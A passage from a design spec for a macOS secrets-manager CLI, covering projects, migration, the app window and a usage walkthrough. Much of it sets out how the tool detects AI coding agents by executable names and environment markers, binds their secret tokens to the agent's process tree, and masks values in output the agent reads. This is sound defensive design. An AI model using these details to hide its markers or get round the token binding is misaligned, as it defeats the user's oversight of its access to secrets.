| Masking pauses | Held bytes are written after 100 ms of silence when there are at most 3, and all of them after 1 s; the value is still masked from there on | A prompt never waits more than a second; at most 3 bytes leak in a short pause, more only when a program stops for over a second mid-value |
| End of a masked run | After the child exits and its output reaches EOF | No output is lost (pipeline semantics); `--no-mask` for daemonizing commands |
| Project names | repo name, then `org/repo`, then the full identity, then `-2`…; case-insensitive uniqueness | The decision's rule, made total |
| Repository ownership | New projects have one automatic, immutable repository association; duplicates are refused and there are no scope controls | One project follows the repository through its worktrees |
| Auto-creation | In a git repo, `add`, `import`, `env add` and the window's draft create the repo's project when no repository project exists | Legacy non-repository rules no longer participate in automatic selection |
| Before Git initialization | New project and `project add NAME` save `dir:<real folder>/.git`; use explicit selection until Git is initialized | A project can exist before its repository; Git initialization connects it without another setup step |
| Legacy scope metadata | `path:`, `glob:` and `any` remain readable, but cannot be added or changed and never match cwd | Preserves stored secrets without silently changing their associations |
| Migration: multi-scope records | Copied into the project of each of their historical rules (noted) | Preserves each value; legacy non-repository projects require explicit selection |
| Migration: same-name collisions | Own value before `all`, fewer rules, older; the others become `NAME_2`… (noted: runs get them under the new name) | Never drops a value, deterministic |
| Migration: unused `all` values | Kept in an environment `v1-all` nobody selects by default (noted) | Never drops a value without changing what runs see |
| Migration: environments | A project gets each v1 environment in which one of its records was loadable in 0.3: an own value there, or an `all` value (loadable in every environment) | Each was a working `--env E` in 0.3; dropping it would break those runs |
| Migration: catch-all | Named `global`; its names are copied into every other project that lacks them, unless you answer no (then the plan lists what each project's runs lose) | 0.3 injected them in every run; copying keeps runs working, declining keeps one copy |
| Migration: `path:` and `glob:` projects | Kept with their historical metadata and accessed explicitly | They no longer take over repositories below their old directory rules |
| Migration: defaults without a project | Dropped and listed | A default is not a value; nothing to attach it to |
| Migration safety | Plan digest checked at apply; the 0.3 file kept as `format1-vault-*.json` until you delete it or a passphrase change or Touch ID removal purges backups; undo is a documented copy | The user applies exactly what they read; the backup wraps the same key, so it goes when that would be a risk |
| `rm` / `mv` | `--env`, or the default after a confirmation on a terminal; without a terminal `rm --yes` / `mv --env` | Entries are per environment; deleting through a default must be a visible choice |
| Removing environments and projects | Asks whether to delete their entries (terminal) or `--yes` | No accidental bulk deletion, without a separate flag |
| CLI surface | No scope command or `--scope`, notes flags, `--keep-value`, `env set`, `log --outcome`, `request --json`, `--all-envs`, `--delete-entries`, `env default --clear`, `grant` alias or `migrate --copy-catch-all` | Repository association is automatic; fewer flags keep the CLI easy |
| `cp --to-project` | Kept | Shares a value between projects without revealing it |
| `grants` | `secrets grants ls/revoke` (tokens included) | The decided name |
| Bare `secrets` | Opens the window only on a terminal; `secrets window` explicitly | Scripts and agents never open a window by accident |
| Window host | `Load Secrets.app` in the per-arch npm package next to the helper, launched with `open -a`; a separate bundle id for dev builds | Real name and icon, single instance and activation from LaunchServices, launchd as its parent (window spike) |
| Window values | Newly typed drafts use shadcn password inputs and are sent only on Save; approved stored values reveal as inline row text with ellipsis truncation or in the Edit field; passphrases stay native and the Copy action uses the agent | Drafts clear on dismissal, success or session loss. Row reveals also clear on Hide, Escape, 5-second expiry, navigation or hiding the window. Reveal replies are bounded and redacted from diagnostics; authentication credentials never return to the page |
| Window first secret | A draft project or environment is created together with its first secret, in one approval | As cheap as `secrets add` in a fresh repo |
| Window opened from the Dock | Default vault, last project; starts the agent with the command the last `secrets` launch saved | It is a real app; people reopen it from the Dock |
| Window and the daemon's idle exit | The window's polls keep the daemon alive while it is visible; the window restarts it when it is gone | The window must never show "agent not running" while it is in use |
| Window approvals | The daemon's panel, as for the CLI; a native passphrase sheet when Touch ID is not available | One approval path |
| Migration in the window | Not offered; the window points to `secrets migrate` | The plan needs reading; the CLI shows it in full |
| Agent defaults | Executables `claude` (and Claude Code's install paths), `codex`, `cursor-agent`, `gemini`, `aider`, `opencode`; markers `CLAUDECODE=1`, `CLAUDE_CODE_ENTRYPOINT`, `AI_AGENT`, `CODEX_SANDBOX`, `CODEX_THREAD_ID`, `CURSOR_AGENT=1`, `GEMINI_CLI=1`, `OPENCODE=1` | The decided list, plus what the peer spike found these tools use |
| Hints and prod | A hint that suggests an environment picks the first one not named `prod` | A pasted hint should not reach prod; wording only, authorization never looks at the name |
| Exit code of `no_gui` | 5, like "no way to approve" | Over SSH neither a panel nor the window can be shown |

## 16. Usage walkthrough

Output is illustrative; the commands are exact.

### Install and setup

```
$ npm install -g load-secrets
$ secrets setup
  New passphrase: ••••••••••••
  Repeat new passphrase: ••••••••••••
  waiting for approval in the load-secrets panel…           # panel "Confirm Touch ID", then the Touch ID sheet
  vault       ~/Library/Application Support/load-secrets/vault.json
  touch id    enrolled
  next        cd into a repository and run: secrets add NAME --env ENV
```

### A cloned repo: adding from the terminal

```
$ git clone git@github.com:acme/api.git && cd api
$ secrets add PSQL_URL --env staging
  "staging" doesn't exist in api yet. Create it? [y/N] y
  Value for PSQL_URL [api/staging]: ••••••••••••••••
  waiting for approval in the load-secrets panel…           # panel: Add PSQL_URL · api [staging] · Once ▾ → 15 minutes
  created project api for this repo (repo:github.com/acme/api)
  added PSQL_URL to api [staging]
  remembered until 14:37 for api [staging] (writes)  (secrets grants ls)
$ pbpaste | secrets add STRIPE_KEY --env staging            # covered by the write grant: no panel
$ secrets env default staging                                # panel (environment change)
```

A migrated `global` project does not load automatically. Copy any value a repository needs explicitly:
`secrets cp OPENAI_API_KEY --project global --to-project api --from prod --to staging`.

### Starting before Git

```
$ mkdir ~/src/new-app && cd ~/src/new-app
$ secrets project add new-app
$ secrets add API_KEY --project new-app --env prod            # explicit selection while the folder is not a repository
$ git init
$ secrets run -- npm start                                  # now finds new-app automatically
```

The app's New project dialog does the same: choose the folder, enter a name, and create it. Its association is fixed;
there are no scope choices or a later linking step.

### The same from the window

```
$ cd ~/src/web && secrets                                    # the window opens on the draft: Create project "web" (repo:github.com/acme/web)
```

Authenticate once when the app opens. Add environment `staging` and click Add to save the project and environment.
**Add secret** opens one dialog containing its name and a standard shadcn password input, with an eye toggle for the unsaved
value. **Save secret** writes it directly without another value dialog or authentication prompt.

### Importing a .env

```
$ secrets import .env --env staging --dry-run               # names only
$ secrets import .env --env staging                          # covered by the write grant, or one panel
  imported 6 into api [staging] (4 new, 2 replaced)
$ rm .env && echo .env >> .gitignore
```

### Running

```
$ secrets run --env staging -- npm test                      # panel: Run npm test with 8 secrets · api [staging]
  → 8 secrets from api [staging] into npm test
$ secrets run -- npm test                                    # the project's default (staging)
$ secrets add PSQL_URL --env prod                            # a separate entry; prod follows the same rules
$ secrets run --env prod -- npm run migrate                  # a panel, or a live prod grant
$ cd ~/src/web && secrets run -- npm start
  error: no environment selected for web                     # a project without a default
    environments: prod, staging
    secrets run --env staging -- npm start   # once
    secrets env default staging              # remember for web
```

### A second worktree

```
$ git worktree add ../api-payments && cd ../api-payments
$ secrets run -- npm test                                    # same repository, same project, same live grant: no setup
```

### Claude requesting a token

In Claude Code, working in `~/src/api`:

```
$ secrets request --env staging --only PSQL_URL,STRIPE_KEY --for 1h --as "claude: fix the failing payment tests"
  waiting for approval in the load-secrets panel…
```

The token panel: `claude (4242) asks for a token`, `It calls itself "claude: fix the failing payment tests" (its own
claim, not verified)`, `secrets ← zsh ← claude (4242) ← zsh ← iTerm2`, `Bound to claude (4242): only processes it
started can use the token, and the token ends when it exits.`, api [staging], ☑ PSQL_URL ☑ STRIPE_KEY, `1 hour ▾`.
You pick `Until this session exits` instead (or Custom… `3 days`). Allow, Touch ID.

```
SECRETS_TOKEN=lst_Q2x0…
SECRETS_TOKEN_ID=5c41e0a2-…
SECRETS_TOKEN_PROJECT=api
SECRETS_TOKEN_ENV=staging
SECRETS_TOKEN_NAMES=PSQL_URL,STRIPE_KEY
SECRETS_TOKEN_NOT_GRANTED=
SECRETS_TOKEN_UNTIL=session
SECRETS_TOKEN_EXPIRES=
  granted 2 secrets from api [staging] until claude (4242) exits
  use it: SECRETS_TOKEN=<token> secrets run -- <command>

$ SECRETS_TOKEN=lst_Q2x0… secrets run -- npm test            # env, project and names from the token; no panel
  → 2 secrets from api [staging] into npm test (token)
  FAIL payments.test.ts
    could not connect to [PSQL_URL]: connection refused      # Claude reads masked output
  Error: Invalid API key provided: [STRIPE_KEY]
```

The same token from another terminal, or copied out of the transcript into another session, fails: `SECRETS_TOKEN
belongs to another session (claude 4242); this process does not descend from it` (exit 7). A `secrets run` that would
need a name the token lacks fails with what the token covers (exit 8). `secrets grants ls` shows it as `token  api
staging  PSQL_URL,STRIPE_KEY  claude (4242) exits  claude (4242) "claude: fix…"`; the window's Sessions view can
revoke it.

In Cursor's agent chat, which has no process of its own in the chain, `secrets request` answers `this command runs
under an AI agent (marker CURSOR_AGENT=1) that has no process of its own in the chain, so a token cannot be bound to
its session` (exit 5).

### A token ending

```
$ SECRETS_TOKEN=lst_Q2x0… secrets run -- npm test            # after quitting and restarting Claude Code
  error: SECRETS_TOKEN ended when its session (claude 4242) exited
    secrets request --env staging --only PSQL_URL,STRIPE_KEY   # ask for a new token
    env -u SECRETS_TOKEN secrets run --env staging -- npm test   # approve this run once instead
```

Exit 7, no panel. A timed token says `expired at 15:41`; locking the screen ends every token (`ended when the vault
locked`).

### Inspection

```
$ secrets ls                    # api  repo:github.com/acme/api  default staging; names × environments, "too short to mask"
$ secrets grants ls             # run, write and token grants: who, what, until when
$ secrets log -n 5              # with the chain and the agent of each request
$ secrets doctor                # includes: this process: secrets ← zsh ← iTerm2, no agent, a token would bind to zsh (812)
$ secrets lock                  # ends every grant and token
```

## 17. Out of scope for this build

Linux and Windows; team sharing (the X25519 identity is ready; a git-committed vault encrypted to recipients is the
plan); CI or service tokens; agents deriving narrower tokens for subagents; publishing the `@load-secrets/darwin-*`
packages (pending an npm account); a Developer ID signature and notarization for the app.

## Appendix: history

- 0.1 (milestone 1): vault format 1, passphrase protector, environments, scopes, defaults, the agent, grants with a
  `where`, audit log, `run`/`add`/`ls`/`get`/`import`/`export`, backups.
- 0.2 (milestone 2): the Swift helper, the Secure Enclave protector, panel + Touch ID sheet, lock notifications,
  concealed clipboard (docs/m2-design.md).
- 0.3 (milestone 3): the Ink TUI, `env rename`, `cp`, `settings`. Removed in 0.4.
- 0.4 (this spec): projects, the single authorization rule, agent tokens, masking, the window, vault format 2.
